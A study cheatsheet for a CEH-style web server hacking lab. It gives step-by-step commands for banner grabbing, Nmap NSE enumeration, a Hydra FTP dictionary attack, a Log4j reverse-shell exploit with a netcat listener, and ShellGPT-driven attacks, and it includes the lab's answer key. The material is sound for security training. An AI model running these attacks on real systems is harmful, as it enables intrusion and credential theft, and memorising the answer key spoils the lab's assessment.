# HACKING WEB SERVERS - ULTIMATE MIND MAP CHEATSHEET

---

## 🌳 THE BIG PICTURE

```
HACKING WEB SERVERS
│
├── WHAT? → Finding and exploiting vulnerabilities in web servers
├── WHY?  → Test security, find weaknesses before real attackers do
├── HOW?  → Footprinting → Enumeration → Attack → Exploit
│
├── WHAT IS A WEB SERVER?
│   ├── Software + Hardware that hosts websites
│   ├── Responds to HTTP requests from browsers
│   ├── Examples: Apache, IIS, Nginx, Tomcat
│   ├── Stores web pages, images, videos
│   └── If hacked → entire website compromised
│
├── WHY ATTACKERS TARGET WEB SERVERS:
│   ├── Steal credentials and passwords
│   ├── Steal business information
│   ├── Deface websites
│   ├── Use as launching pad for more attacks
│   └── Financial gain
│
├── COMMON ATTACK METHODS:
│   ├── DoS/DDoS
│   ├── DNS hijacking
│   ├── Directory traversal
│   ├── MITM attacks
│   ├── Password cracking
│   ├── Brute force attacks
│   ├── Web server misconfiguration exploit
│   ├── HTTP response splitting
│   ├── Web cache poisoning
│   └── Vulnerability exploitation (Log4j, etc.)
│
└── DAMAGE FROM WEB SERVER ATTACKS:
    ├── User account compromise
    ├── Website defacement
    ├── Root access to other systems
    ├── Data theft and tampering
    └── Company reputation damage
```

---

## 🖥️ LAB ENVIRONMENT MAP

```
NETWORK: 10.10.1.0/24
│
├── 🟥 Parrot Security (10.10.1.13)
│   ├── Login: attacker / toor
│   ├── Role: ATTACKER in all labs
│   ├── Tools: Netcat, Telnet, Nmap, Hydra, ShellGPT
│   └── Used in: Lab 1, Lab 2, Lab 3
│
├── 🟩 Windows 11 (10.10.1.11)
│   ├── Login: Admin / Pa$$w0rd
│   ├── Role: TARGET (FTP server hosted here)
│   ├── FTP path: C:\FTP
│   └── Used in: Lab 2 Task 1
│
├── 🟨 Ubuntu (10.10.1.9)
│   ├── Login: Ubuntu / toor
│   ├── Role: TARGET (Log4j vulnerable server)
│   ├── Tools: Docker, Log4j vulnerable Apache Tomcat
│   └── Used in: Lab 2 Task 2
│
├── 🟪 Windows Server 2022 (10.10.1.22)
│   ├── Role: Web server footprinting target
│   └── Used in: Lab 3
│
└── EXTERNAL TARGETS:
    ├── www.moviescope.com (banner grabbing)
    ├── www.goodshopping.com (Nmap enumeration)
    └── certifiedhacker.com (directory traversal, mirroring)
```

---

## 📘 LAB 1: FOOTPRINT THE WEB SERVER

### WHAT IS WEB SERVER FOOTPRINTING
```
WEB SERVER FOOTPRINTING:
│
├── WHAT? → Gathering information about a web server
├── WHY?  → Know what you're attacking before you attack
├── GOAL → Find server type, version, OS, technologies used
│
├── INFORMATION YOU CAN GATHER:
│   ├── Server software (Apache, IIS, Nginx)
│   ├── Server version
│   ├── Operating system
│   ├── Content type
│   ├── Last modified dates
│   ├── ETag information
│   ├── Directory structure
│   ├── Open ports and services
│   └── Firewall presence
│
└── WHY THIS MATTERS:
    ├── Most exploits are VERSION-SPECIFIC
    ├── Need to know WHAT server to find RIGHT exploit
    └── Different servers have different vulnerabilities
```

---

### 🔴 TASK 1: FOOTPRINT USING NETCAT AND TELNET

#### WHAT ARE THESE TOOLS
```
NETCAT (nc):
│
├── WHAT? → "Swiss Army Knife" of networking
├── PURPOSE → Read and write data across network connections
├── USED FOR → Banner grabbing, port scanning, file transfer
└── ALSO CALLED → nc

TELNET:
│
├── WHAT? → Client-server network protocol
├── PURPOSE → Connect to remote systems
├── WEAKNESS → No encryption, no authentication
├── USED FOR → Banner grabbing, testing connections
└── NOTE → Data sent in PLAIN TEXT (insecure)
```

#### WHAT IS BANNER GRABBING
```
BANNER GRABBING:
│
├── WHAT? → Sending a request to server and reading the response header
├── WHY?  → Server response reveals its identity
│
├── WHAT YOU LEARN:
│   ├── Server software name (Apache, IIS, etc.)
│   ├── Server version number
│   ├── Content type
│   ├── Last modified date
│   ├── ETag
│   └── Accept ranges
│
└── SIMPLE ANALOGY:
    ├── Like calling a business
    ├── They answer: "Hello, ABC Corp, how can I help?"
    ├── Now you know WHO you're talking to
    └── Same with web servers - they identify themselves
```

#### HOW - Step by Step
```
Machine: Parrot Security (10.10.1.13)
│
├── STEP 1: Become root
│   ├── sudo su
│   └── Password: toor
│
├── METHOD 1: NETCAT BANNER GRABBING
│   │
│   ├── STEP 2: Connect to target
│   │   └── nc -vv www.moviescope.com 80
│   │       ├── nc = netcat command
│   │       ├── -vv = very verbose (detailed output)
│   │       ├── www.moviescope.com = target website
│   │       └── 80 = HTTP port
│   │
│   ├── STEP 3: Send HTTP request
│   │   ├── Type: GET / HTTP/1.0
│   │   └── Press Enter TWICE
│   │
│   └── STEP 4: Read the response
│       ├── Content-Type: text/html
│       ├── Last-Modified: [date]
│       ├── Accept-Ranges: bytes
│       ├── ETag: [value]
│       └── Server: [SERVER NAME AND VERSION] ← KEY INFO!
│
├── STEP 5: Clear screen
│   └── clear
│
└── METHOD 2: TELNET BANNER GRABBING
    │
    ├── STEP 6: Connect using Telnet
    │   └── telnet www.moviescope.com 80
    │       ├── telnet = telnet command
    │       ├── www.moviescope.com = target
    │       └── 80 = HTTP port
    │
    ├── STEP 7: Send HTTP request
    │   ├── Type: GET / HTTP/1.0
    │   └── Press Enter TWICE
    │
    └── STEP 8: Read the response
        └── Same information as Netcat
            └── Server: Microsoft-IIS/10.0 (example)
```

#### BANNER GRABBING FLOW
```
ATTACKER (Parrot)              WEB SERVER
│                                │
├── nc/telnet to port 80 ──────→│
│                                │
├── "GET / HTTP/1.0" ──────────→│
│                                │
│   ◄── Response header ────────┤
│       Server: Apache/2.4.52   │
│       Content-Type: text/html │
│       Last-Modified: [date]   │
│       ETag: [value]           │
│                                │
└── NOW KNOW: Server type       │
    and version!                 │
```

---

### 🔴 TASK 2: ENUMERATE USING NMAP SCRIPTING ENGINE (NSE)

#### WHAT IS NSE
```
NMAP SCRIPTING ENGINE (NSE):
│
├── WHAT? → Extension of Nmap with custom scripts
├── PURPOSE → Automate advanced scanning tasks
├── SCRIPTS → Hundreds of pre-built scripts for different tasks
│
├── WHAT IT CAN DO:
│   ├── Enumerate directories and files
│   ├── Discover hostnames
│   ├── Check for HTTP TRACE method
│   ├── Detect Web Application Firewalls (WAF)
│   ├── Find vulnerabilities
│   └── Gather detailed server info
│
└── SCRIPT CATEGORIES:
    ├── http-enum → Find directories and files
    ├── hostmap-bfk → Discover hostnames
    ├── http-trace → Check TRACE method
    └── http-waf-detect → Detect WAF
```

#### HOW - Step by Step
```
Machine: Parrot Security (10.10.1.13)
Target: www.goodshopping.com
│
├── STEP 1: Become root
│   ├── sudo su
│   └── Password: toor
│
├── SCAN 1: Enumerate Directories
│   │
│   ├── COMMAND:
│   │   └── nmap -sV --script=http-enum www.goodshopping.com
│   │       ├── -sV = version detection
│   │       └── --script=http-enum = enumerate web directories
│   │
│   └── RESULT: Lists directories, files, applications
│       ├── /admin/
│       ├── /images/
│       ├── /css/
│       └── etc.
│
├── SCAN 2: Discover Hostnames
│   │
│   ├── COMMAND:
│   │   └── nmap --script hostmap-bfk
│   │       -script-args hostmap-bfk.prefix=hostmap-
│   │       www.goodshopping.com
│   │
│   └── RESULT: Hostnames resolving to the domain
│
├── SCAN 3: HTTP TRACE Check
│   │
│   ├── COMMAND:
│   │   └── nmap --script http-trace -d www.goodshopping.com
│   │       └── -d = debugging output
│   │
│   ├── WHAT IS TRACE?
│   │   ├── HTTP method that echoes back requests
│   │   ├── Should be DISABLED on production servers
│   │   └── If enabled → security vulnerability
│   │
│   └── RESULT: Shows if TRACE method is enabled
│
└── SCAN 4: Web Application Firewall Detection
    │
    ├── COMMAND:
    │   └── nmap -p80 --script http-waf-detect
    │       www.goodshopping.com
    │       ├── -p80 = scan port 80 only
    │       └── --script http-waf-detect = detect WAF
    │
    ├── HOW IT WORKS:
    │   ├── Sends malicious payloads to target
    │   ├── Checks if responses change
    │   └── Changed response = WAF present
    │
    └── RESULT: Whether WAF/IDS/IPS is present
```

#### NSE COMMANDS QUICK REFERENCE
```bash
# Enumerate directories
nmap -sV --script=http-enum [target]

# Discover hostnames
nmap --script hostmap-bfk -script-args hostmap-bfk.prefix=hostmap- [target]

# Check HTTP TRACE
nmap --script http-trace -d [target]

# Detect WAF
nmap -p80 --script http-waf-detect [target]
```

---

## 📘 LAB 2: PERFORM WEB SERVER ATTACKS

### 🔴 TASK 1: CRACK FTP CREDENTIALS (Dictionary Attack)

#### WHAT IS A DICTIONARY ATTACK
```
DICTIONARY ATTACK:
│
├── WHAT? → Try every word from a list as a password
├── TOOL → THC Hydra (automated password cracker)
├── NEEDS → Wordlist files (lists of usernames and passwords)
│
├── HOW IT WORKS:
│   ├── Load list of possible usernames
│   ├── Load list of possible passwords
│   ├── Try EVERY combination
│   ├── Username1 + Password1
│   ├── Username1 + Password2
│   ├── Username1 + Password3
│   ├── ... (thousands of combinations)
│   └── When login succeeds → CRACKED!
│
├── FTP (File Transfer Protocol):
│   ├── Used to transfer files between computers
│   ├── Default port: 21
│   ├── Requires username + password
│   └── If cracked → attacker can access/modify files
│
└── SIMPLE ANALOGY:
    ├── Like trying every key on a key ring
    ├── Until one opens the lock
    └── Dictionary = the key ring with thousands of keys
```

#### HOW - Step by Step
```
Machine: Parrot Security (10.10.1.13)
Target: Windows 11 (10.10.1.11)
│
├── PHASE 1: RECONNAISSANCE
│   │
│   ├── STEP 1: Scan for FTP port
│   │   ├── sudo su (password: toor)
│   │   ├── nmap -p 21 10.10.1.11
│   │   └── Result: Port 21 OPEN (FTP service running)
│   │
│   ├── STEP 2: Verify FTP server exists
│   │   ├── ftp 10.10.1.11
│   │   ├── Prompts for username/password
│   │   └── Confirms FTP server is active
│   │
│   └── STEP 3: Try random credentials
│       ├── Enter random username/password
│       ├── Login FAILS
│       └── Need to crack credentials
│
├── PHASE 2: PREPARE WORDLISTS
│   │
│   ├── STEP 4: Copy wordlists
│   │   ├── Places → Desktop
│   │   ├── Navigate to: CEHv13 Module 13 Hacking Web Servers
│   │   ├── Copy: Wordlists folder
│   │   └── Paste on Desktop
│   │
│   └── FILES IN WORDLISTS:
│       ├── Usernames.txt → list of possible usernames
│       └── Passwords.txt → list of possible passwords
│
├── PHASE 3: CRACK WITH HYDRA
│   │
│   ├── STEP 5: Run Hydra
│   │   └── hydra -L /home/attacker/Desktop/Wordlists/Usernames.txt
│   │       -P /home/attacker/Desktop/Wordlists/Passwords.txt
│   │       ftp://10.10.1.11
│   │   │
│   │   ├── hydra → the cracking tool
│   │   ├── -L → username list file (capital L = file)
│   │   ├── -P → password list file (capital P = file)
│   │   └── ftp://10.10.1.11 → target FTP server
│   │
│   └── STEP 6: Wait for results
│       ├── Hydra tries ALL combinations
│       ├── Takes some time
│       └── Shows cracked credentials when found
│           ├── Martin : apple
│           └── (other users found)
│
├── PHASE 4: VERIFY ACCESS
│   │
│   ├── STEP 7: Login with cracked credentials
│   │   ├── ftp 10.10.1.11
│   │   ├── Username: Martin
│   │   ├── Password: apple
│   │   └── LOGIN SUCCESSFUL!
│   │
│   ├── STEP 8: Prove access
│   │   ├── mkdir Hacked
│   │   └── Creates "Hacked" folder on target
│   │
│   └── STEP 9: Verify on target
│       ├── Switch to Windows 11
│       ├── Navigate to C:\FTP
│       └── See "Hacked" folder → CONFIRMED!
│
└── PHASE 5: EXPLORE
    ├── Type: help → see all FTP commands
    └── Type: quit → exit FTP
```

#### HYDRA COMMAND EXPLAINED
```
hydra -L /path/Usernames.txt -P /path/Passwords.txt ftp://10.10.1.11
│
├── hydra        → password cracking tool
├── -L           → load username LIST from file
│   └── (lowercase -l = single username)
├── -P           → load password LIST from file
│   └── (lowercase -p = single password)
├── ftp://       → protocol to attack
└── 10.10.1.11   → target IP address
```

#### FTP ATTACK FLOW
```
ATTACKER (Parrot)              FTP SERVER (Windows 11)
│                                │
├── nmap -p 21 → Port OPEN      │
│                                │
├── hydra starts trying:         │
│   ├── admin:password → FAIL   │
│   ├── admin:123456 → FAIL     │
│   ├── Martin:test → FAIL      │
│   ├── Martin:apple → SUCCESS! │
│   └── ....                     │
│                                │
├── ftp login: Martin/apple ───→│
│                                ├── ACCESS GRANTED
│                                │
├── mkdir Hacked ──────────────→│
│                                ├── Folder created at C:\FTP
│                                │
└── FULL FTP ACCESS!             │
```

---

### 🔴 TASK 2: EXPLOIT LOG4J VULNERABILITY

#### WHAT IS LOG4J
```
LOG4J VULNERABILITY:
│
├── WHAT? → Critical vulnerability in Java logging library
├── CVE → CVE-2021-44228 (also called Log4Shell/LogJam)
├── TYPE → Zero-day Remote Code Execution (RCE)
├── SEVERITY → CRITICAL (10/10 CVSS score)
│
├── HOW IT WORKS:
│   ├── Log4j is a logging tool for Java applications
│   ├── It logs user input (like usernames, search queries)
│   ├── Log4j supports JNDI lookups
│   ├── JNDI can connect to remote servers (LDAP)
│   ├── Attacker puts MALICIOUS JNDI lookup in input
│   ├── Server PROCESSES the input as a command
│   ├── Server connects to attacker's server
│   └── Attacker gets REMOTE CODE EXECUTION
│
├── SIMPLE ANALOGY:
│   ├── Imagine a notebook that writes down everything you say
│   ├── But if you say a MAGIC WORD
│   ├── The notebook comes alive and does whatever you command
│   └── Log4j = that notebook, JNDI payload = magic word
│
└── AFFECTED SOFTWARE:
    ├── Apache Tomcat
    ├── Apache Struts
    ├── Minecraft servers
    ├── Steam
    ├── iCloud
    └── Thousands of Java applications
```

#### HOW - Step by Step
```
PHASE 1: SET UP VULNERABLE SERVER (Ubuntu - 10.10.1.9)
│
├── STEP 1: Login and become root
│   ├── sudo su
│   └── Password: toor
│
├── STEP 2: Install Docker
│   ├── sudo apt-get update
│   ├── sudo apt-get install docker.io
│   └── Type Y when asked
│
├── STEP 3: Build vulnerable server
│   ├── cd log4j-shell-poc/
│   └── docker build -t log4j-shell-poc .
│
├── STEP 4: Run vulnerable server
│   └── docker run --network host log4j-shell-poc
│
└── Leave server running (port 8080)


PHASE 2: RECONNAISSANCE (Parrot Security - 10.10.1.13)
│
├── STEP 1: Scan target
│   ├── sudo su (password: toor)
│   └── nmap -sV -sC 10.10.1.9
│       ├── -sV = version detection
│       └── -sC = default scripts
│
├── STEP 2: Analyze results
│   ├── Port 8080 OPEN
│   ├── Service: Apache Tomcat/Coyote 1.1
│   └── Running on JSP (Java)
│
├── STEP 3: Search for exploits
│   └── searchsploit -t Apache RCE
│       └── Find: "Apache Log4j 2 - Remote Command Execution"
│
└── STEP 4: Verify vulnerable server
    ├── Open Firefox
    ├── Go to: http://10.10.1.9:8080
    └── See login page = vulnerable server running


PHASE 3: PREPARE EXPLOIT (Parrot Security)
│
├── STEP 1: Navigate to exploit directory
│   └── cd log4j-shell-poc/
│
├── STEP 2: Install JDK 8
│   ├── Open new terminal → sudo su
│   ├── tar -xf jdk-8u202-linux-x64.tar.gz
│   └── mv jdk1.8.0_202 /usr/bin/
│
├── STEP 3: Update poc.py with correct JDK path
│   ├── pluma poc.py
│   │
│   ├── Line 62: CHANGE
│   │   ├── FROM: jdk1.8.0_20/bin/javac
│   │   └── TO:   /usr/bin/jdk1.8.0_202/bin/javac
│   │
│   ├── Line 87: CHANGE
│   │   ├── FROM: jdk1.8.0_20/bin/java
│   │   └── TO:   /usr/bin/jdk1.8.0_202/bin/java
│   │
│   ├── Line 99: CHANGE
│   │   ├── FROM: jdk1.8.0_20/bin/java
│   │   └── TO:   /usr/bin/jdk1.8.0_202/bin/java
│   │
│   └── Save and close
│
├── STEP 4: Start netcat listener (NEW terminal)
│   └── nc -lvp 9001
│       ├── -l = listen mode
│       ├── -v = verbose
│       └── -p 9001 = on port 9001
│
└── STEP 5: Run the exploit
    └── python3 poc.py --userip 10.10.1.13
        --webport 8000 --lport 9001
    │
    ├── --userip = attacker's IP
    ├── --webport = web server port for exploit
    └── --lport = listener port (where shell connects back)
    
    → GENERATES PAYLOAD (copy it!)


PHASE 4: DELIVER PAYLOAD
│
├── STEP 1: Switch to Firefox browser
├── STEP 2: On the login page (http://10.10.1.9:8080)
│   ├── Username: PASTE THE PAYLOAD HERE
│   ├── Password: anything
│   └── Click Login
│
└── Server processes the payload through Log4j


PHASE 5: GET SHELL ACCESS
│
├── STEP 1: Switch to netcat listener terminal
│   └── REVERSE SHELL IS OPEN!
│
├── STEP 2: Run commands on target
│   ├── pwd → see current directory
│   ├── whoami → shows "root"
│   └── You have ROOT ACCESS to the web server!
│
└── COMPLETE SERVER COMPROMISE!
```

#### LOG4J ATTACK FLOW
```
ATTACKER (Parrot)              VULNERABLE SERVER (Ubuntu)
10.10.1.13                     10.10.1.9:8080
│                                │
├── nmap scan → port 8080 open   │
├── searchsploit → Log4j vuln   │
│                                │
├── Start listener (port 9001)   │
├── Run poc.py → generates       │
│   malicious payload            │
│                                │
├── Paste payload in             │
│   Username field ─────────────→│
│                                ├── Log4j PROCESSES payload
│                                ├── JNDI lookup triggered
│                                ├── Connects back to attacker
│   ◄── Reverse shell ──────────┤
│                                │
├── whoami → root                │
├── Full access!                 │
│                                │
└── SERVER COMPROMISED!          │
```

---

## 📘 LAB 3: WEB SERVER HACKING USING AI

### 🔴 TASK 1: USING ShellGPT

#### WHAT IS ShellGPT
```
ShellGPT (sgpt):
│
├── WHAT? → AI-powered command-line tool
├── PURPOSE → Generate and execute security commands using AI
├── HOW? → Tell it what you want in plain English
│         → It generates the right command
│         → Execute it directly
│
├── ADVANTAGES:
│   ├── Don't need to memorize commands
│   ├── AI suggests best tools and options
│   ├── Faster than manual command writing
│   └── Learns from context
│
└── USAGE:
    └── sgpt --shell "Your request in plain English"
```

#### HOW - Step by Step
```
Machine: Parrot Security (10.10.1.13)
│
├── STEP 1: Setup ShellGPT
│   ├── sudo su (password: toor)
│   ├── bash sgpt.sh
│   ├── Enter AI Activation Key
│   └── ShellGPT configured
│
├── STEP 2: Directory Traversal Attack
│   ├── COMMAND:
│   │   └── sgpt --shell "Perform a directory traversal on
│   │       target url https://certifiedhacker.com using gobuster"
│   ├── Type: E (to execute)
│   └── RESULT: Lists directories found on the website
│       ├── /docs → Status code
│       ├── /images
│       ├── /admin
│       └── etc.
│
├── STEP 3: FTP Brute Force
│   ├── COMMAND:
│   │   └── sgpt --shell "Attempt FTP login on target IP
│   │       10.10.1.11 with hydra using usernames and passwords
│   │       file from /home/attacker/Wordlists"
│   ├── Type: E (to execute)
│   └── RESULT: Cracked FTP credentials
│
├── STEP 4: Web Server Footprinting
│   ├── COMMAND:
│   │   └── sgpt --shell "Perform webserver footprinting
│   │       on target IP 10.10.1.22"
│   ├── Type: E (to execute)
│   └── RESULT: Server information revealed
│
├── STEP 5: Footprinting with Netcat
│   ├── COMMAND:
│   │   └── sgpt --shell "Perform web server footprinting
│   │       on target IP 10.10.1.22 using Netcat by sending
│   │       an HTTP request and analyzing the response."
│   ├── Type: E (to execute)
│   └── RESULT: Banner information
│
└── STEP 6: Website Mirroring
    ├── COMMAND:
    │   └── sgpt --shell "Mirror the target website
    │       certifiedhacker.com"
    ├── Type: E (to execute)
    ├── RESULT: Complete copy of website downloaded
    ├── Navigate to: Places → Home → certifiedhacker.com
    └── Open index.html → See mirrored website
```

#### ShellGPT COMMANDS REFERENCE
```bash
# Setup
bash sgpt.sh
# Enter activation key when prompted

# Directory traversal
sgpt --shell "Perform a directory traversal on target url https://certifiedhacker.com using gobuster"

# FTP brute force
sgpt --shell "Attempt FTP login on target IP 10.10.1.11 with hydra using usernames and passwords file from /home/attacker/Wordlists"

# Web server footprinting
sgpt --shell "Perform webserver footprinting on target IP 10.10.1.22"

# Footprinting with Netcat
sgpt --shell "Perform web server footprinting on target IP 10.10.1.22 using Netcat by sending an HTTP request and analyzing the response."

# Website mirroring
sgpt --shell "Mirror the target website certifiedhacker.com"

# Mirror with httrack
sgpt --shell "Mirror the target website https://certifiedhacker.com with httrack on desktop"
```

---

## 📋 ALL COMMANDS IN ONE PLACE

### Banner Grabbing
```bash
# Netcat banner grabbing
nc -vv www.moviescope.com 80
# Then type: GET / HTTP/1.0
# Press Enter twice

# Telnet banner grabbing
telnet www.moviescope.com 80
# Then type: GET / HTTP/1.0
# Press Enter twice
```

### Nmap NSE Scripts
```bash
# Enumerate web directories
nmap -sV --script=http-enum [target]

# Discover hostnames
nmap --script hostmap-bfk -script-args hostmap-bfk.prefix=hostmap- [target]

# Check HTTP TRACE method
nmap --script http-trace -d [target]

# Detect WAF
nmap -p80 --script http-waf-detect [target]

# Version and script scan
nmap -sV -sC [target]
```

### FTP Cracking
```bash
# Scan for FTP port
nmap -p 21 10.10.1.11

# Test FTP connection
ftp 10.10.1.11

# Hydra dictionary attack
hydra -L /path/Usernames.txt -P /path/Passwords.txt ftp://10.10.1.11

# FTP commands after login
mkdir Hacked    # create directory
help            # list all commands
quit            # exit FTP
```

### Log4j Exploit
```bash
# === ON UBUNTU (Setup vulnerable server) ===
sudo apt-get update
sudo apt-get install docker.io
cd log4j-shell-poc/
docker build -t log4j-shell-poc .
docker run --network host log4j-shell-poc

# === ON PARROT (Attack) ===
# Scan target
nmap -sV -sC 10.10.1.9

# Search for exploits
searchsploit -t Apache RCE

# Extract and move JDK
tar -xf jdk-8u202-linux-x64.tar.gz
mv jdk1.8.0_202 /usr/bin/

# Edit poc.py (3 path changes)
pluma poc.py

# Start listener
nc -lvp 9001

# Run exploit
python3 poc.py --userip 10.10.1.13 --webport 8000 --lport 9001

# After getting shell
pwd
whoami
```

---

## ❓ ANSWERS TO ALL QUESTIONS

```
Q 13.1.1.1 → Web server application hosting www.moviescope.com?
ANSWER: Microsoft-IIS/10.0

Q 13.1.2.1 → Port number of ms-wbt-server on www.goodshopping.com?
ANSWER: 3389

Q 13.1.2.2 → Is WAF configured for www.goodshopping.com?
ANSWER: NO

Q 13.2.1.1 → Password of user Martin?
ANSWER: apple

Q 13.2.1.2 → User with password "qwerty"?
ANSWER: Jason

Q 13.2.2.1 → http-server-header from nmap scan on 10.10.1.9?
ANSWER: Apache-Coyote/1.1

Q 13.3.1.1 → Status code of /docs directory on certifiedhacker.com?
ANSWER: 302
```

---

## 🧩 HOW ALL LABS CONNECT

```
COMPLETE WEB SERVER HACKING PROCESS:
│
├── LAB 1: FOOTPRINTING (Information Gathering)
│   ├── Task 1: Banner grabbing → Know server type/version
│   ├── Task 2: NSE enumeration → Find directories, WAF, services
│   └── LESSON: Know your target before attacking
│
├── LAB 2: ATTACKING (Exploitation)
│   ├── Task 1: FTP credential cracking → Gain file access
│   ├── Task 2: Log4j exploitation → Gain root shell access
│   └── LESSON: Different attack methods for different vulns
│
└── LAB 3: AI-ASSISTED HACKING
    ├── Task 1: ShellGPT → Automate all above tasks
    └── LESSON: AI makes hacking faster and easier

ATTACK CHAIN:
Footprint → Enumerate → Find Vulnerability → Exploit → Access
```

---

## 🛡️ DEFENSE CHEATSHEET

```
HOW TO PROTECT WEB SERVERS:
│
├── AGAINST BANNER GRABBING:
│   ├── Modify server headers (hide version info)
│   ├── Use mod_headers in Apache
│   └── Configure IIS to remove server header
│
├── AGAINST FTP ATTACKS:
│   ├── Use SFTP instead of FTP
│   ├── Strong passwords
│   ├── Account lockout after failed attempts
│   ├── Limit FTP access to specific IPs
│   └── Disable anonymous FTP
│
├── AGAINST LOG4J:
│   ├── Update Log4j to latest version (2.17.0+)
│   ├── Set log4j2.formatMsgNoLookups=true
│   ├── Remove JndiLookup class from classpath
│   └── Use WAF rules to block JNDI payloads
│
├── AGAINST DIRECTORY TRAVERSAL:
│   ├── Remove unnecessary directories
│   ├── Restrict directory listing
│   ├── Use proper access controls
│   └── Delete default/sample files
│
└── GENERAL:
    ├── Keep software updated
    ├── Use WAF
    ├── Regular security scanning
    ├── Disable unnecessary services
    ├── Proper error handling (don't reveal info)
    └── Security monitoring and logging
```

---

## 🔑 REMEMBER THESE FOREVER

```
1.  FOOTPRINT first → Know server type before attacking
2.  Banner grabbing with nc/telnet → GET / HTTP/1.0 + Enter twice
3.  Nmap NSE → Powerful scripts for web server enumeration
4.  FTP default port = 21
5.  Hydra = #1 tool for password cracking
6.  hydra -L users.txt -P pass.txt ftp://target
7.  Log4j = Critical Java vulnerability (CVE-2021-44228)
8.  Log4j payload goes in USERNAME field
9.  nc -lvp [port] = Start listener for reverse shell
10. ShellGPT automates everything with plain English commands
11. Always check if WAF exists before attacking
12. NEVER attack without authorization!
```